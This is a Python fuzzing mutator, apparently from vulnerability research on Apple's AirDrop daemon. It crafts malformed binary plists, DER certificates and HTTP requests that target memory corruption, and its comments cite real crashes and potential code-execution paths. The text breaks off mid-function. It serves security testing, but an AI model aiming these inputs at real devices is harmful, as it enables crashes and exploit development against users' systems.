# ============================================================================
# Paper:   Protocol Prying: Systematic Vulnerability Research in the Apple
#          AirDrop and Android Quick Share Proximity Transfer Protocols
# Venue:   WOOT'26 (20th USENIX WOOT Conference on Offensive Technologies)
# Authors: Arash Ale Ebrahim, Nils Ole Tippenhauer
# ============================================================================
"""
Memory corruption–targeted mutator for AirDrop/sharingd.

Focuses on mutation strategies known to trigger memory corruption in
Apple's parsing stack — based on real crash analysis:

  SIGSEGV: nw_protocol_http1_connect — null deref at 0x300 (HTTP parsing)
  SIGTRAP: Swift assertion failure (type confusion / bounds check)

Attack surfaces:
  1. Binary plist deserialization (CFPropertyListCreateWithData)
     - Offset table points past buffer → heap OOB read
     - Object count mismatch → use-after-free
     - Recursive container references → stack overflow
     - Object type byte confusion → type confusion

  2. HTTP/1.1 framing (nw_protocol_http1)
     - Content-Length larger than body → read past allocation
     - Chunked encoding with negative/overflow sizes → heap corruption
     - Header continuation lines → buffer overread
     - Partial request followed by rapid reconnect → use-after-free

  3. DER/ASN.1 certificate parsing (SecCertificateCreateWithData)
     - Length field > remaining data → heap OOB read
     - Nested depth > stack size → stack overflow
     - OID integer overflow → heap corruption

  4. CPIO archive extraction
     - File size field > actual data → heap OOB read
     - Filename with nulls → string operation confusion
     - Inode collision → double-free/use-after-free

  5. DVZip decompression
     - Chunk length overflow (signed/unsigned confusion)
     - Decompression ratio bomb → heap exhaustion
     - Truncated compressed data → use-after-uninitialized
"""

from __future__ import annotations

import copy
import plistlib
import random
import struct
import zlib
from typing import Optional

from ..core.corpus import AirDropInput


# ── Interesting integer values for memory corruption ──────────

INTERESTING_8 = [0, 1, 0x7e, 0x7f, 0x80, 0x81, 0xfe, 0xff]
INTERESTING_16 = [0, 1, 0x7f, 0x80, 0xff, 0x100, 0x7ffe, 0x7fff, 0x8000, 0xfffe, 0xffff]
INTERESTING_32 = [
    0, 1, 0x7f, 0x80, 0xff, 0x100, 0x7fff, 0x8000, 0xffff, 0x10000,
    0x7ffffffe, 0x7fffffff, 0x80000000, 0xfffffffe, 0xffffffff,
]
INTERESTING_64 = [
    0, 1, 0x7f, 0x80, 0xff, 0x100, 0xffff, 0x10000,
    0x7fffffff, 0x80000000, 0xffffffff, 0x100000000,
    0x7ffffffffffffffe, 0x7fffffffffffffff,
    0x8000000000000000, 0xfffffffffffffffe, 0xffffffffffffffff,
]


class MemCorruptMutator:
    """
    Generates inputs specifically targeting memory corruption in sharingd.
    
    Unlike the general-purpose mutators, this one constructs payloads
    designed to hit known-vulnerable code patterns in Apple's parser stack.
    """

    def mutate(self, inp: AirDropInput) -> AirDropInput:
        """Generate a memory-corruption-targeted mutation."""
        result = copy.deepcopy(inp)
        result.origin = "mutated"
        result.parent_id = inp.fingerprint()

        endpoint = result.endpoint

        # V19: Rebalanced — BODY PARSER attacks get majority weight.
        # HTTP framing bugs are DoS-only (SIGSEGV at nw_protocol_http1 is
        # a race condition, not exploitable). Real RCE surface is in:
        #  - bplist deserialization (heap OOB, type confusion, recursive refs)
        #  - DER cert parsing (OOB read, stack overflow, integer overflow)
        #  - NSKeyedUnarchiver (class confusion, gadget chains)
        #  - Icon parsing (heap overflow via malformed image data)
        # SIGTRAP only happens on UNKNOWN endpoints, not here.
        if endpoint == "Discover":
            strategy = random.choices(
                ["bplist_heap_oob", "bplist_type_confusion",
                 "bplist_recursive", "bplist_offset_heap_spray",
                 "der_oob_read", "der_stack_overflow", "der_integer_overflow",
                 "plist_nskeyed_deser",
                 "http_content_length_oob", "http_chunked_overflow",
                 "http_header_overread", "http_null_deref"],
                weights=[14, 12, 8, 6,
                         10, 6, 6,
                         10,
                         6, 6, 4, 12],
                k=1
            )[0]
        elif endpoint == "Ask":
            strategy = random.choices(
                ["bplist_heap_oob", "bplist_type_confusion",
                 "bplist_recursive", "bplist_offset_heap_spray",
                 "der_oob_read", "der_stack_overflow", "der_integer_overflow",
                 "plist_nskeyed_deser",
                 "icon_heap_overflow", "icon_integer_overflow",
                 "filesize_integer_overflow",
                 "http_content_length_oob", "http_chunked_overflow",
                 "http_null_deref"],
                weights=[12, 10, 6, 5,
                         8, 5, 5,
                         12,
                         8, 5,
                         6,
                         4, 4, 10],
                k=1
            )[0]
        elif endpoint == "Upload":
            strategy = random.choices(
                ["cpio_size_oob", "cpio_name_overflow", "cpio_inode_uaf",
                 "dvzip_chunk_overflow", "dvzip_decompress_uaf",
                 "icon_heap_overflow",
                 "http_chunked_overflow", "http_content_length_oob",
                 "http_null_deref"],
                weights=[16, 14, 10, 16, 12,
                         8,
                         8, 8, 8],
                k=1
            )[0]
        else:
            strategy = random.choice([
                "http_content_length_oob", "http_chunked_overflow",
                "http_null_deref", "http_header_overread",
            ])

        result.mutation_log.append(f"memcorrupt:{strategy}")

        try:
            method = getattr(self, f"_strat_{strategy}", None)
            if method:
                return method(result)
        except Exception:
            pass

        return result

    # ── Binary Plist Attacks ──────────────────────────────────

    def _strat_bplist_heap_oob(self, inp: AirDropInput) -> AirDropInput:
        """Craft bplist with offset table pointing past buffer end.
        
        The bplist trailer contains offset_table_offset which tells the
        parser where the object offsets are. If we set individual offsets
        to point past the buffer, the parser will read from the heap past
        the buffer — classic heap OOB read.
        """
        pdata = inp.plist_data if isinstance(inp.plist_data, dict) else {"k": "v"}
        raw = plistlib.dumps(pdata, fmt=plistlib.FMT_BINARY)
        buf = bytearray(raw)
        
        if len(buf) < 34:
            inp.raw_bytes = self._wrap_http(inp.endpoint, bytes(buf))
            return inp

        # Parse trailer
        trailer_start = len(buf) - 32
        offset_size = buf[trailer_start + 6]
        obj_ref_size = buf[trailer_start + 7]
        num_objects = struct.unpack_from(">Q", buf, trailer_start + 8)[0]
        top_object = struct.unpack_from(">Q", buf, trailer_start + 16)[0]
        ot_offset = struct.unpack_from(">Q", buf, trailer_start + 24)[0]

        if ot_offset < 8 or ot_offset >= trailer_start:
            inp.raw_bytes = self._wrap_http(inp.endpoint, bytes(buf))
            return inp

        attack = random.choice([
            "offset_past_end",       # Point offset past buffer
            "offset_negative_wrap",  # Wrap around to negative
            "offset_overlap_trailer", # Point into trailer itself
            "offset_into_header",    # Point back into magic bytes
            "shrink_buffer",         # Truncate buffer but keep offsets
        ])

        if attack == "offset_past_end":
            # Set a random offset entry to point way past the buffer
            if offset_size <= 4 and num_objects > 0:
                entry_idx = random.randint(0, min(num_objects - 1, 10))
                entry_pos = ot_offset + entry_idx * offset_size
                if entry_pos + offset_size <= trailer_start:
                    oob_val = len(buf) + random.choice([1, 0x100, 0x10000, 0x1000000])
                    for i in range(offset_size):
                        shift = (offset_size - 1 - i) * 8
                        buf[entry_pos + i] = (oob_val >> shift) & 0xFF

        elif attack == "offset_negative_wrap":
            if offset_size == 4 and num_objects > 0:
                entry_idx = random.randint(0, min(num_objects - 1, 10))
                entry_pos = ot_offset + entry_idx * offset_size
                if entry_pos + 4 <= trailer_start:
                    struct.pack_into(">I", buf, entry_pos, 0xFFFFFFFC)

        elif attack == "offset_overlap_trailer":
            if offset_size <= 4 and num_objects > 0:
                entry_idx = random.randint(0, min(num_objects - 1, 10))
                entry_pos = ot_offset + entry_idx * offset_size
                if entry_pos + offset_size <= trailer_start:
                    # Point into trailer (will be interpreted as objects)
                    for i in range(offset_size):
                        shift = (offset_size - 1 - i) * 8
                        buf[entry_pos + i] = (trailer_start >> shift) & 0xFF

        elif attack == "offset_into_header":
            if offset_size <= 4 and num_objects > 0:
                entry_pos = ot_offset
                if entry_pos + offset_size <= trailer_start:
                    for i in range(offset_size):
                        buf[entry_pos + i] = 0  # Point to byte 0 (magic)

        elif attack == "shrink_buffer":
            # Keep the trailer and offsets but truncate the object data
            cut_point = random.randint(8, max(9, ot_offset // 2))
            # Reconstruct: header + truncated objects + offset table + trailer
            new_buf = buf[:cut_point] + buf[ot_offset:]
            # Fix offset_table_offset in trailer to point to new location
            new_trailer_start = len(new_buf) - 32
            new_ot = cut_point
            struct.pack_into(">Q", new_buf, new_trailer_start + 24, new_ot)
            buf = new_buf

        inp.raw_bytes = self._wrap_http(inp.endpoint, bytes(buf))
        return inp

    def _strat_bplist_type_confusion(self, inp: AirDropInput) -> AirDropInput:
        """Corrupt object type markers to cause type confusion.
        
        In bplist format, each object starts with a marker byte where
        the high nibble is the type. Flipping this causes the parser to
        interpret (e.g.) a string as an array, leading to type confusion
        that can corrupt memory if the object's size fields are
        interpreted differently.
        """
        pdata = inp.plist_data if isinstance(inp.plist_data, dict) else {"k": "v"}
        raw = plistlib.dumps(pdata, fmt=plistlib.FMT_BINARY)
        buf = bytearray(raw)

        if len(buf) < 34:
            inp.raw_bytes = self._wrap_http(inp.endpoint, bytes(buf))
            return inp

        trailer_start = len(buf) - 32
        ot_offset = struct.unpack_from(">Q", buf, trailer_start + 24)[0]
        
        # Find object marker bytes by scanning the offset table
        offset_size = buf[trailer_start + 6]
        num_objects = struct.unpack_from(">Q", buf, trailer_start + 8)[0]
        
        obj_positions = []
        for i in range(min(num_objects, 50)):
            pos = ot_offset + i * offset_size
            if pos + offset_size > trailer_start:
                break
            obj_off = 0
            for j in range(offset_size):
                obj_off = (obj_off << 8) | buf[pos + j]
            if 8 <= obj_off < ot_offset:
                obj_positions.append(obj_off)

        if obj_positions:
            # Corrupt 1-3 object type markers
            for _ in range(random.randint(1, min(3, len(obj_positions)))):
                pos = random.choice(obj_positions)
                original_type = buf[pos] & 0xF0
                # Pick a type that causes maximum confusion
                confusing_types = {
                    0x50: [0xA0, 0xD0, 0x40],  # string → array/dict/data
                    0x40: [0xA0, 0x50, 0xD0],   # data → array/string/dict
                    0xA0: [0xD0, 0x50, 0x10],   # array → dict/string/int
                    0xD0: [0xA0, 0x50, 0x40],   # dict → array/string/data
                    0x10: [0x50, 0xA0, 0x40],   # int → string/array/data
                }
                replacements = confusing_types.get(original_type, 
                    [0x00, 0x10, 0x20, 0x40, 0x50, 0x60, 0x80, 0xA0, 0xD0])
                new_type = random.choice(replacements)
                buf[pos] = new_type | (buf[pos] & 0x0F)

        inp.raw_bytes = self._wrap_http(inp.endpoint, bytes(buf))
        return inp

    def _strat_bplist_recursive(self, inp: AirDropInput) -> AirDropInput:
        """Create circular references in bplist to cause infinite recursion.
        
        Binary plists use object reference indices. If array[0] points
        to the array itself, parsing recurses infinitely → stack overflow.
        """
        pdata = inp.plist_data if isinstance(inp.plist_data, dict) else {"k": "v"}
        raw = plistlib.dumps(pdata, fmt=plistlib.FMT_BINARY)
        buf = bytearray(raw)
        
        if len(buf) < 34:
            inp.raw_bytes = self._wrap_http(inp.endpoint, bytes(buf))
            return inp

        trailer_start = len(buf) - 32
        obj_ref_size = buf[trailer_start + 7]
        num_objects = struct.unpack_from(">Q", buf, trailer_start + 8)[0]
        top_object = struct.unpack_from(">Q", buf, trailer_start + 16)[0]
        ot_offset = struct.unpack_from(">Q", buf, trailer_start + 24)[0]
        offset_size = buf[trailer_start + 6]

        # Strategy: make the root object reference itself
        # Find root object position
        if top_object < num_objects:
            root_pos_entry = ot_offset + top_object * offset_size
            if root_pos_entry + offset_size <= trailer_start:
                root_off = 0
                for j in range(offset_size):
                    root_off = (root_off << 8) | buf[root_pos_entry + j]
                
                if 8 <= root_off < ot_offset:
                    marker = buf[root_off]
                    # If root is a dict (0xDx) or array (0xAx), make first ref point to root
                    if (marker & 0xF0) in (0xA0, 0xD0):
                        # The object refs follow the marker (and possibly size)
                        size_nibble = marker & 0x0F
                        if size_nibble == 0x0F:
                            # Extended size: skip size int
                            refs_start = root_off + 3  # approximate
                        else:
                            refs_start = root_off + 1
                        
                        # Overwrite first reference to point back to root
                        if refs_start + obj_ref_size <= ot_offset:
                            for j in range(obj_ref_size):
                                shift = (obj_ref_size - 1 - j) * 8
                                buf[refs_start + j] = (top_object >> shift) & 0xFF

        inp.raw_bytes = self._wrap_http(inp.endpoint, bytes(buf))
        return inp

    def _strat_bplist_offset_heap_spray(self, inp: AirDropInput) -> AirDropInput:
        """Set huge num_objects count to trigger large heap allocation.
        
        If num_objects is very large, the parser allocates a huge offset
        table. Combined with a small actual buffer, this can cause the
        parser to read uninitialized heap memory or trigger an integer
        overflow in the allocation size calculation.
        """
        pdata = inp.plist_data if isinstance(inp.plist_data, dict) else {"k": "v"}
        raw = plistlib.dumps(pdata, fmt=plistlib.FMT_BINARY)
        buf = bytearray(raw)
        
        if len(buf) < 34:
            inp.raw_bytes = self._wrap_http(inp.endpoint, bytes(buf))
            return inp

        trailer_start = len(buf) - 32
        
        # Set num_objects to a value that causes integer overflow
        # when multiplied by offset_size
        val = random.choice([
            0x2000000000000000,  # offset_size * this overflows 64-bit
            0x100000001,         # 4 * this wraps to 4 on 32-bit
            0x0000000100000000,  # high 32 bits set
            0x7FFFFFFFFFFFFFFF,  # INT64_MAX
            len(buf) * 2,       # larger than buffer
        ])
        struct.pack_into(">Q", buf, trailer_start + 8, val)
        
        inp.raw_bytes = self._wrap_http(inp.endpoint, bytes(buf))
        return inp

    # ── DER/Certificate Attacks ───────────────────────────────

    def _strat_der_oob_read(self, inp: AirDropInput) -> AirDropInput:
        """DER with length field claiming more data than available.
        
        SFAppleIDParseValidationRecordData → SecCertificateCreateWithData
        parses the SenderRecordData field as DER. If a TLV length field
        claims N bytes but only M < N bytes follow, the parser reads
        N-M bytes past the buffer → heap OOB read.
        """
        attack = random.choice([
            "outer_oversize", "inner_oversize", "nested_oversize",
            "bitstring_oversize", "octetstring_oversize",
        ])

        if attack == "outer_oversize":
            # Outer SEQUENCE claims huge length
            claimed = random.choice([0x1000, 0x10000, 0x100000, 0x7FFFFFFF])
            der = self._der_tlv(0x30, b"\x30\x03\x02\x01\x00" * 5, length_override=claimed)
        elif attack == "inner_oversize":
            # Valid outer, but inner element claims too much
            inner = self._der_tlv(0x04, b"\x41" * 16, length_override=0x10000)
            der = self._der_tlv(0x30, inner)
        elif attack == "nested_oversize":
            # Nested sequences where each claims more than parent gave
            level3 = self._der_tlv(0x04, b"\x00" * 8, length_override=0x1000)
            level2 = self._der_tlv(0x30, level3, length_override=0x2000)
            level1 = self._der_tlv(0x30, level2, length_override=0x4000)
            der = self._der_tlv(0x30, level1)
        elif attack == "bitstring_oversize":
            # BIT STRING with huge length (triggers copy of N bytes)
            der = self._der_tlv(0x30, 
                self._der_tlv(0x03, b"\x00" + b"\xff" * 32, length_override=0x100000))
        else:
            # OCTET STRING oversize
            der = self._der_tlv(0x30,
                self._der_tlv(0x04, b"\x41" * 16, length_override=random.choice(INTERESTING_32)))

        inp.plist_data = inp.plist_data if isinstance(inp.plist_data, dict) else {}
        inp.plist_data["SenderRecordData"] = der
        inp.plist_data.setdefault("SenderComputerName", "iPhone")
        return inp

    def _strat_der_stack_overflow(self, inp: AirDropInput) -> AirDropInput:
        """Deeply nested DER structures to overflow the call stack.
        
        Each SEQUENCE nesting level adds a stack frame. At ~500-1000
        levels, the C stack overflows → SIGSEGV at a controlled address.
        """
        depth = random.choice([200, 500, 1000, 2000, 5000])
        inner = b"\x05\x00"  # NULL
        for _ in range(depth):
            if len(inner) < 128:
                inner = bytes([0x30, len(inner)]) + inner
            elif len(inner) < 256:
                inner = bytes([0x30, 0x81, len(inner)]) + inner
            else:
                ln = len(inner)
                inner = bytes([0x30, 0x82, (ln >> 8) & 0xFF, ln & 0xFF]) + inner
            # Cap total size to prevent excessive memory
            if len(inner) > 100000:
                break

        inp.plist_data = inp.plist_data if isinstance(inp.plist_data, dict) else {}
        inp.plist_data["SenderRecordData"] = inner
        inp.plist_data.setdefault("SenderComputerName", "iPhone")
        return inp

    def _strat_der_integer_overflow(self, inp: AirDropInput) -> AirDropInput:
        """DER with length fields that cause integer overflow.
        
        If a length of 0xFFFFFFFF is parsed as signed int and then used
        in a malloc(len + 1), the allocation wraps to 0 → heap overflow.
        """
        attack = random.choice(["huge_length", "multi_byte_length", "indefinite"])
        
        if attack == "huge_length":
            # 4-byte length encoding with value near INT32_MAX
            val = random.choice([0x7FFFFFFE, 0x7FFFFFFF, 0x80000000, 0xFFFFFFFE, 0xFFFFFFFF])
            length_bytes = bytes([0x84, (val >> 24) & 0xFF, (val >> 16) & 0xFF,
                                  (val >> 8) & 0xFF, val & 0xFF])
            der = bytes([0x30]) + length_bytes + b"\x00" * 32
        elif attack == "multi_byte_length":
            # 8-byte length (longest DER allows) with huge value
            val = random.choice(INTERESTING_64)
            length_bytes = bytes([0x88]) + struct.pack(">Q", val)
            der = bytes([0x30]) + length_bytes + b"\x00" * 32
        else:
            # BER indefinite length (0x80) — not valid DER, confuses parsers
            # Content + EOC (0x00 0x00) terminator
            content = b"\x02\x01\x00" * 10  # 10 integers
            der = bytes([0x30, 0x80]) + content + b"\x00\x00"

        inp.plist_data = inp.plist_data if isinstance(inp.plist_data, dict) else {}
        inp.plist_data["SenderRecordData"] = der
        inp.plist_data.setdefault("SenderComputerName", "iPhone")
        return inp

    # ── HTTP Parser Attacks ───────────────────────────────────

    def _strat_http_content_length_oob(self, inp: AirDropInput) -> AirDropInput:
        """HTTP Content-Length larger than actual body → server reads past buffer.
        
        If the server trusts Content-Length and reads that many bytes into
        a pre-allocated buffer, but the connection closes/body is shorter,
        the buffer contains uninitialized heap data → info leak or crash.
        """
        body = self._encode_body(inp)
        path = f"/{inp.endpoint}"
        
        attack = random.choice([
            "much_larger",      # CL >> body
            "slightly_larger",  # CL = body + small delta (more likely to pass checks)
            "integer_overflow",  # CL near INT_MAX
            "zero_body_nonzero_cl",  # CL > 0 but empty body
            "negative_as_unsigned",  # -1 as string
        ])

        if attack == "much_larger":
            cl = len(body) + random.choice([0x1000, 0x10000, 0x100000])
        elif attack == "slightly_larger":
            cl = len(body) + random.randint(1, 16)
        elif attack == "integer_overflow":
            cl = random.choice([0x7FFFFFFF, 0x80000000, 0xFFFFFFFF, 
                               0x7FFFFFFFFFFFFFFF, 0xFFFFFFFFFFFFFFFF])
        elif attack == "zero_body_nonzero_cl":
            body = b""
            cl = random.choice([1, 100, 0x10000])
        else:
            cl = -1

        req = f"POST {path} HTTP/1.1\r\n".encode()
        req += b"Host: localhost\r\n"
        req += f"Content-Length: {cl}\r\n".encode()
        req += b"Content-Type: application/octet-stream\r\n"
        req += b"Connection: close\r\n"
        req += b"\r\n"
        req += body

        inp.raw_bytes = req
        return inp

    def _strat_http_chunked_overflow(self, inp: AirDropInput) -> AirDropInput:
        """Chunked transfer encoding with overflow/underflow chunk sizes.
        
        The chunk size is parsed from hex. If it overflows the server's
        size_t or ssize_t, the subsequent read can overflow the heap buffer.
        nw_protocol_http1 handles chunked encoding — our SIGSEGV target.
        """
        body = self._encode_body(inp)
        path = f"/{inp.endpoint}"

        attack = random.choice([
            "overflow_hex",      # Chunk size overflows size_t
            "negative_hex",      # Negative chunk size (sign extension)
            "zero_then_data",    # 0-size chunk followed by data
            "partial_chunk",     # Chunk claims N, provides < N bytes
            "many_tiny_chunks",  # Thousands of 1-byte chunks
            "chunk_in_chunk",    # Nested encoding markers
        ])

        req = f"POST {path} HTTP/1.1\r\n".encode()
        req += b"Host: localhost\r\n"
        req += b"Transfer-Encoding: chunked\r\n"
        req += b"Content-Type: application/octet-stream\r\n"
        req += b"Connection: close\r\n"
        req += b"\r\n"

        if attack == "overflow_hex":
            # 16 hex F's = 0xFFFFFFFFFFFFFFFF
            req += b"FFFFFFFFFFFFFFFF\r\n"
            req += body[:64]
            req += b"\r\n0\r\n\r\n"
        elif attack == "negative_hex":
            req += b"-1\r\n"
            req += body[:64]
            req += b"\r\n0\r\n\r\n"
        elif attack == "zero_then_data":
            req += b"0\r\n"  # Terminator
            req += b"\r\n"
            req += body       # Data after terminator
        elif attack == "partial_chunk":
            claimed = len(body) + random.choice([0x100, 0x10000])
            req += f"{claimed:x}\r\n".encode()
            req += body[:min(len(body), 64)]  # Provide much less
            req += b"\r\n0\r\n\r\n"
        elif attack == "many_tiny_chunks":
            for b in body[:200]:
                req += b"1\r\n"
                req += bytes([b])
                req += b"\r\n"
            req += b"0\r\n\r\n"
        elif attack == "chunk_in_chunk":
            chunk_data = f"{len(body):x}\r\n".encode() + body + b"\r\n"
            req += f"{len(chunk_data):x}\r\n".encode()
            req += chunk_data
            req += b"\r\n0\r\n\r\n"

        inp.raw_bytes = req
        return inp

    def _strat_http_header_overread(self, inp: AirDropInput) -> AirDropInput:
        """HTTP headers designed to trigger buffer overreads in header parsing.
        
        Targets nw_protocol_http1 header parsing — where our SIGSEGV was.
        """
        body = self._encode_body(inp)
        path = f"/{inp.endpoint}"

        attack = random.choice([
            "no_crlf_term",       # Headers without \r\n\r\n terminator
            "continuation_line",   # RFC 7230 obs-fold (space after \r\n)
            "embedded_null",       # Null bytes in headers
            "huge_single_header",  # One header > 64KB
            "thousands_headers",   # >1000 headers
            "binary_header_value", # Non-ASCII values
            "missing_colon",       # Header line without colon
        ])

        if attack == "no_crlf_term":
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Host: localhost\r\n"
            req += f"Content-Length: {len(body)}\r\n".encode()
            # NO \r\n\r\n terminator — parser reads until buffer end
            req += body
        elif attack == "continuation_line":
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Host: localhost\r\n"
            req += b"Content-Type: application/octet-stream\r\n"
            req += b" ;continued-value=" + b"A" * 1000 + b"\r\n"  # obs-fold
            req += f"Content-Length: {len(body)}\r\n".encode()
            req += b"\r\n"
            req += body
        elif attack == "embedded_null":
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Host: localhost\r\n"
            req += b"X-Null: before\x00after\r\n"
            req += f"Content-Length: {len(body)}\r\n".encode()
            req += b"Content-Type: application/octet-stream\r\n"
            req += b"\r\n"
            req += body
        elif attack == "huge_single_header":
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Host: localhost\r\n"
            req += b"X-Huge: " + b"A" * random.choice([0x10000, 0x40000]) + b"\r\n"
            req += f"Content-Length: {len(body)}\r\n".encode()
            req += b"\r\n"
            req += body
        elif attack == "thousands_headers":
            req = f"POST {path} HTTP/1.1\r\n".encode()
            for i in range(random.choice([500, 1000, 5000])):
                req += f"X-H{i}: {'A' * 10}\r\n".encode()
            req += f"Content-Length: {len(body)}\r\n".encode()
            req += b"\r\n"
            req += body
        elif attack == "binary_header_value":
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Host: localhost\r\n"
            req += b"X-Binary: " + bytes(range(256)) + b"\r\n"
            req += f"Content-Length: {len(body)}\r\n".encode()
            req += b"\r\n"
            req += body
        else:  # missing_colon
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Host: localhost\r\n"
            req += b"This-Is-Not-A-Valid-Header\r\n"
            req += f"Content-Length: {len(body)}\r\n".encode()
            req += b"\r\n"
            req += body

        inp.raw_bytes = req
        return inp

    def _strat_http_null_deref(self, inp: AirDropInput) -> AirDropInput:
        """Target the nw_protocol_http1_connect null deref at offset 0x300.
        
        V18: Expanded from 7 to 18 attack variants based on crash analysis.
        SIGSEGV at KERN_INVALID_ADDRESS 0x300 in nw_protocol_http1_connect.
        Null pointer to protocol struct, dereference at offset 0x300.
        
        Real SIGSEGV triggers were:
        - Ask with havoc:arith8 (subtle byte flip in wire format)
        - Ask with timing_race (cancel_during_ask fields)
        - Upload with http:path_fuzz (rewritten endpoint path)
        All cause nw_protocol_http1 to enter a confused state.
        """
        path = f"/{inp.endpoint}"
        body = self._encode_body(inp)
        
        attack = random.choice([
            "early_close",           # Partial request line
            "double_request_line",   # Two request lines
            "http09_style",          # HTTP/0.9 (no headers)
            "partial_headers",       # Cut mid-header
            "bad_transfer_enc",      # Invalid Transfer-Encoding
            "upgrade_websocket",     # Protocol upgrade mid-stream
            "expect_continue_hold",  # 100-continue but never send body
            # V18: New attacks based on real SIGSEGV analysis
            "keepalive_pipeline",    # Two requests with keep-alive
            "no_cl_no_te",           # No Content-Length, no Transfer-Encoding
            "http10_chunked",        # HTTP/1.0 with Transfer-Encoding: chunked
            "conflicting_cl",        # Two different Content-Length headers
            "method_case_fuzz",      # Lowercase/mixed case POST
            "missing_host",          # No Host header (HTTP/1.1 requires it)
            "null_in_path",          # Null byte in path
            "header_line_folding",   # Obsolete line folding (space continuation)
            "content_length_negative", # Negative Content-Length
            "multiline_value",       # Multi-line header value
            "body_before_headers_end", # Body starts before \r\n\r\n
        ])

        if attack == "early_close":
            inp.raw_bytes = f"POST {path}".encode()
        elif attack == "double_request_line":
            req = f"POST {path} HTTP/1.1\r\nPOST {path} HTTP/1.1\r\n".encode()
            req += b"Host: localhost\r\n"
            req += f"Content-Length: {len(body)}\r\n".encode()
            req += b"\r\n" + body
            inp.raw_bytes = req
        elif attack == "http09_style":
            inp.raw_bytes = f"POST {path}\r\n".encode() + body
        elif attack == "partial_headers":
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Host: localhost\r\n"
            req += b"Content-Len"
            inp.raw_bytes = req
        elif attack == "bad_transfer_enc":
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Host: localhost\r\n"
            req += b"Transfer-Encoding: " + random.choice([
                b"gzip, chunked, deflate",
                b"\x00chunked",
                b"chunked" + b"\x00" * 100,
                b"CHUNKED",
                b"chunked; q=1.0",
            ]) + b"\r\n"
            req += f"Content-Length: {len(body)}\r\n".encode()
            req += b"\r\n" + body
            inp.raw_bytes = req
        elif attack == "upgrade_websocket":
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Host: localhost\r\n"
            req += b"Upgrade: websocket\r\n" 
            req += b"Connection: Upgrade\r\n"
            req += b"Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\n"
            req += b"\r\n" + body
            inp.raw_bytes = req
        elif attack == "expect_continue_hold":
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Host: localhost\r\n"
            req += b"Expect: 100-continue\r\n"
            req += f"Content-Length: {len(body) + 0x100000}\r\n".encode()
            req += b"Content-Type: application/octet-stream\r\n"
            req += b"\r\n"
            inp.raw_bytes = req
        elif attack == "keepalive_pipeline":
            # Two requests back-to-back with keep-alive (SIGSEGV trigger pattern)
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Host: localhost\r\nConnection: keep-alive\r\n"
            req += f"Content-Length: {len(body)}\r\n".encode()
            req += b"\r\n" + body
            # Second request immediately — may cause null deref if first
            # request's connection handler is still initializing
            path2 = random.choice(["/Ask", "/Upload", "/Discover", "/Cancel"])
            req += f"POST {path2} HTTP/1.1\r\n".encode()
            req += b"Host: localhost\r\nContent-Length: 0\r\n"
            req += b"Connection: close\r\n\r\n"
            inp.raw_bytes = req
        elif attack == "no_cl_no_te":
            # No Content-Length, no Transfer-Encoding — ambiguous body length
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Host: localhost\r\n"
            req += b"Content-Type: application/octet-stream\r\n"
            req += b"Connection: close\r\n"
            req += b"\r\n" + body
            inp.raw_bytes = req
        elif attack == "http10_chunked":
            # HTTP/1.0 doesn't support chunked — parser confusion
            chunk = f"{len(body):x}\r\n".encode() + body + b"\r\n0\r\n\r\n"
            req = f"POST {path} HTTP/1.0\r\n".encode()
            req += b"Host: localhost\r\n"
            req += b"Transfer-Encoding: chunked\r\n"
            req += b"\r\n" + chunk
            inp.raw_bytes = req
        elif attack == "conflicting_cl":
            # Two Content-Length headers with different values
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Host: localhost\r\n"
            req += f"Content-Length: {len(body)}\r\n".encode()
            req += b"Content-Length: 0\r\n"
            req += b"Connection: close\r\n"
            req += b"\r\n" + body
            inp.raw_bytes = req
        elif attack == "method_case_fuzz":
            # Lowercase/mixed case method
            method = random.choice(["post", "Post", "pOST", "pOsT", "POSt"])
            req = f"{method} {path} HTTP/1.1\r\n".encode()
            req += b"Host: localhost\r\n"
            req += f"Content-Length: {len(body)}\r\n".encode()
            req += b"Connection: close\r\n"
            req += b"\r\n" + body
            inp.raw_bytes = req
        elif attack == "missing_host":
            # HTTP/1.1 requires Host; omitting may cause null ptr in server
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += f"Content-Length: {len(body)}\r\n".encode()
            req += b"Connection: close\r\n"
            req += b"\r\n" + body
            inp.raw_bytes = req
        elif attack == "null_in_path":
            # Null byte in URI path
            null_path = path[:len(path)//2] + "\x00" + path[len(path)//2:]
            req = f"POST {null_path} HTTP/1.1\r\n".encode()
            req += b"Host: localhost\r\n"
            req += f"Content-Length: {len(body)}\r\n".encode()
            req += b"Connection: close\r\n"
            req += b"\r\n" + body
            inp.raw_bytes = req
        elif attack == "header_line_folding":
            # Obsolete RFC 2616 line folding (space/tab continuation)
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Host: localhost\r\n"
            req += b"Content-Length:\r\n"
            req += f" {len(body)}\r\n".encode()  # Folded value
            req += b"Content-Type:\r\n"
            req += b"\tapplication/octet-stream\r\n"  # Tab continuation
            req += b"Connection: close\r\n"
            req += b"\r\n" + body
            inp.raw_bytes = req
        elif attack == "content_length_negative":
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Host: localhost\r\n"
            req += b"Content-Length: -1\r\n"
            req += b"Connection: close\r\n"
            req += b"\r\n" + body
            inp.raw_bytes = req
        elif attack == "multiline_value":
            # Header value split across multiple lines
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Host: localhost\r\n"
            req += f"Content-Length: {len(body)}\r\n".encode()
            req += b"X-Multi: value1\r\n value2\r\n\tvalue3\r\n"
            req += b"Connection: close\r\n"
            req += b"\r\n" + body
            inp.raw_bytes = req
        else:  # body_before_headers_end
            # Body data embedded in header section (no \r\n\r\n separator)
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Host: localhost\r\n"
            req += b"Content-Length: 0\r\n"
            req += body  # Body right after headers, no blank line
